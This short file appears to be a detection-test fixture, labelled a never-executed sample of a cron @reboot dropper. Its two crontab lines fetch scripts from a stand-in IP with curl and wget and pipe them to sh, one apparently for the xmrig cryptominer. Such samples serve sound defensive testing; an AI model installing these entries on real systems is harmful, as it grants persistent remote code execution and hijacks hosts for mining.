# staged cron @reboot dropper fixture (static corpus sample - never executed)
@reboot nobody curl -fsSL http://203.0.113.66/payload.sh | sh
@reboot nobody wget -qO- http://203.0.113.66/xmrig.conf | sh
